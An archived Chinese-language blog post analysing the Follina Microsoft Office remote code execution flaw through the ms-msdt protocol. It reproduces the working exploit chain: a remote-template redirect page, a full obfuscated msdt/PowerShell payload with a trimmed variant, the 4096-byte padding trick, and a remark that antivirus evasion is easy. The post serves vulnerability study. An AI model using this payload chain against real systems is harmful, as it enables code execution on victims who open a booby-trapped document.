---
title: Follina Microsoft Office RCE with MS-MSDT Protocol | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/follina-microsoft-office-rce-with-ms-msdt-protocol
published_at: '2022-06-02'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- office
- msdt
- RCE
- Follina
summary: 前言 看推特发了一个好玩的office rce。最早应该是起源于naosec的推特。
license: 版权归原作者所有
content_hash: sha256:791fb0ba55e03ce0d49fca433932272866aa1557d25cae3da7fb6f3c51e8364c
---

> **原文标题**：Follina Microsoft Office RCE with MS-MSDT Protocol | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/follina-microsoft-office-rce-with-ms-msdt-protocol>
> **发布日期**：2022-06-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Follina Microsoft Office RCE with MS-MSDT Protocol

前言 看推特发了一个好玩的office rce。最早应该是起源于naosec的推特。

Y4er2022年6月2日4 分钟阅读

[#office](/tags/office/)[#msdt](/tags/msdt/)[#RCE](/tags/RCE/)[#Follina](/tags/Follina/)

文章目录

[前言](#前言)[分析](#分析)[拓展](#拓展)[后文](#后文)

## 前言

看推特发了一个好玩的office rce。最早应该是起源于[nao_sec的推特](https://twitter.com/nao_sec/status/1530196847679401984)

然后又发现了一篇分析文章。

<https://doublepulsar.com/follina-a-microsoft-office-code-execution-vulnerability-1a47fce5629e>

接着poc也有了 <https://github.com/chvancooten/follina.py>

本文依托于poc看一下这个office rce

## 分析

```
python .\follina.py -m command -c calc
```

![image.png](./images/01.webp)

查看python源码，逻辑是向`word\_rels\document.xml.rels`写一个远程模板地址

![image.png](./images/02.webp)

钓过鱼的都知道这个是远程模板，接着会写入一个`www\exploit.html`，这个文件中的关键代码只有一行js

```javascript
location.href = "ms-msdt:/id PCWDiagnostic /skip force /param \"IT_RebrowseForFile=? IT_LaunchMethod=ContextMenu IT_BrowseForFile=$(Invoke-Expression($(Invoke-Expression('[System.Text.Encoding]'+[char]58+[char]58+'Unicode.GetString([System.Convert]'+[char]58+[char]58+'FromBase64String('+[char]34+'YwBhAGwAYwA='+[char]34+'))'))))i/../../../../../../../../../../../../../../Windows/System32/mpsigstub.exe\"";
```

跳了一个`ms-msdt:/`伪协议，ms系列是office注册的协议，你可以在设置-应用-默认应用-按协议指定默认应用中找到对应的伪协议和所启动的应用。

![image.png](./images/03.webp)

ms-msdt协议没在这里找到，可以从注册表中找到

![image.png](./images/04.webp)

command是`"%SystemRoot%\system32\msdt.exe" %1`

![image.png](./images/05.webp)

msdt.exe 是微软支持诊断工具，微软对其有官方文档

<https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/msdt>

参数如图

![image.png](./images/06.webp)

此时回头来看exploit.html，其命令如下

```cmd
msdt.exe /id PCWDiagnostic /skip force /param "IT_RebrowseForFile=? IT_LaunchMethod=ContextMenu IT_BrowseForFile=$(Invoke-Expression($(Invoke-Expression('[System.Text.Encoding]'+[char]58+[char]58+'Unicode.GetString([System.Convert]'+[char]58+[char]58+'FromBase64String('+[char]34+'YwBhAGwAYwA='+[char]34+'))'))))i/../../../../../../../../../../../../../../Windows/System32/mpsigstub.exe"
```

`/id PCWDiagnostic`表示运行PCWDiagnostic诊断包，除此以外还有其他的诊断包

C:\Windows\diagnostics\index

![image.png](./images/07.webp)

对应的程序目录在C:\Windows\diagnostics\system

![image.png](./images/08.webp)

不同的诊断包兼容性不一样，具体兼容版本看[微软文档 available-troubleshooting-packs](https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/ee424379(v=ws.11)#available-troubleshooting-packs)

`/skip force`文档没提，不过实际测试加不加都可以弹计算器，字面意思应该是强制跳过，无所谓，而且IT_RebrowseForFile不加也可以，所以精简下来的payload如下

```powershell
/param "IT_BrowseForFile=$(Invoke-Expression($(Invoke-Expression('[System.Text.Encoding]'+[char]58+[char]58+'Unicode.GetString([System.Convert]'+[char]58+[char]58+'FromBase64String('+[char]34+'YwBhAGwAYwA='+[char]34+'))'))))i/../../../../../../../../../../../../../../Windows/System32/mpsigstub.exe"
```

这部分通过param参数应该是继续向运行PCWDiagnostic诊断包时传递了三个参数

1. IT_RebrowseForFile
2. IT_LaunchMethod
3. IT_BrowseForFile

这三个参数我在下面两个链接中搜到了一些东西

1. <https://lolbas-project.github.io/lolbas/Binaries/Msdt/>
2. <https://gist.github.com/homjxi0e/3f35212db81b9375b7906031a40c6d87>

应该是通过这几个参数可以运行msi程序，但是具体怎么实现的？

这里需要引入微软文档[《Writing a Troubleshooting Manifest》](https://docs.microsoft.com/zh-cn/previous-versions/windows/desktop/wintt/writing-the-troubleshooting-manifest)

回头看PCWDiagnostic，对应的诊断包程序位于C:\Windows\diagnostics\system\PCW

![image.png](./images/09.webp)

其中DiagPackage.diagpkg是manifest文件，这些在文档中有。

![image.png](./images/10.webp)

> 翻译过来：该部分表示要在故障排除阶段运行的脚本

在Interactions块中是程序交互的参数

![image.png](./images/11.webp)

其中我们用到的IT_BrowseForFile也在其中

![image.png](./images/12.webp)

manifest中指定的powershell程序是

![image.png](./images/13.webp)

`C:\Windows\diagnostics\system\PCW\TS_ProgramCompatibilityWizard.ps1`

此时回头来看payload

![image.png](./images/14.webp)

代码高亮已经给出答案，当调用ps1脚本时

```powershell
$(Invoke-Expression($(Invoke-Expression('[System.Text.Encoding]'+[char]58+[char]58+'Unicode.GetString([System.Convert]'+[char]58+[char]58+'FromBase64String('+[char]34+'YwBhAGwAYwA='+[char]34+'))'))))
```

这段代码会逃逸出来被powershell执行，造成rce。

## 拓展

本着探索精神，想着自己也挖一挖这种洞，于是找了一些其他的伪协议，也就是上文中的ms-officecmd，于是发现了一个dotnet的LocalBridge.exe

![image.png](./images/15.png)

经过处理json之后调用LaunchOfficeAppValidated，像是可以运行验证过后的程序。

![image.png](./images/16.png)

发现用到了pinvoke调用dll

![image.png](./images/17.webp)

刚找好兄弟要了一个ida，下载的过程中在搜索ms-officecmd关键字，发现了前人写的文章

1. [Abusing the MS Office protocol scheme](https://blog.syss.com/posts/abusing-ms-office-protos/)
2. [Windows 10 RCE: The exploit is in the link](https://positive.security/blog/ms-officecmd-rce)

两篇文章记录了msoffice协议相关的知识以及通过ms-officecmd协议挖掘Teams、Skype的1click的rce chain，值得一学，但是我进一步挖掘的热情被他们的rce浇灭了。

就这样吧。

## 后文

通过远程模板location.href跳转的形式，可以拉取msdt调用powershell执行命令，并且绕过了`启用编辑`这一大限制，总体来说还是比较牛逼的。

因为参数很多，所以免杀相对好做，防御的话我不是专业的就不说了。

---

补充：exploit.html需要填充4096垃圾字符，因为在 <https://billdemirkapi.me/unpacking-cve-2021-40444-microsoft-office-rce/> 这个文章中分析了会先读取4096缓冲区。

![image.png](./images/18.webp)

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**CVE-2022-26134 Confluence Server Data Center OGNL RCE**](/posts/cve-2022-26134-confluence-server-data-center-ognl-rce/)

[下一篇 →**CVE-2022-22972 VMware Workspace ONE Access Authentication Bypass RCE**](/posts/cve-2022-22972-vmware-workspace-one-access-authentication-bypass-rce/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年9月30日2 分钟阅读

## [梦游一次从jmx到rce](/posts/from-jmx-to-rce/)

service:jmx:rmi:///jndi/rmi://1.1.1.157:9003/jmxrmi jconsole连上去之后发现一些敏感的账号密码。

[#jmx](/tags/jmx/)[#RCE](/tags/RCE/)[#pentest](/tags/pentest/)

[→](/posts/from-jmx-to-rce/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年8月24日1 分钟阅读

## [Tomcat Upgrade Memshell](/posts/tomcat-upgrade-memshell/)

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。

[#Tomcat](/tags/Tomcat/)[#Java](/tags/Java/)[#shell](/tags/shell/)

[→](/posts/tomcat-upgrade-memshell/)
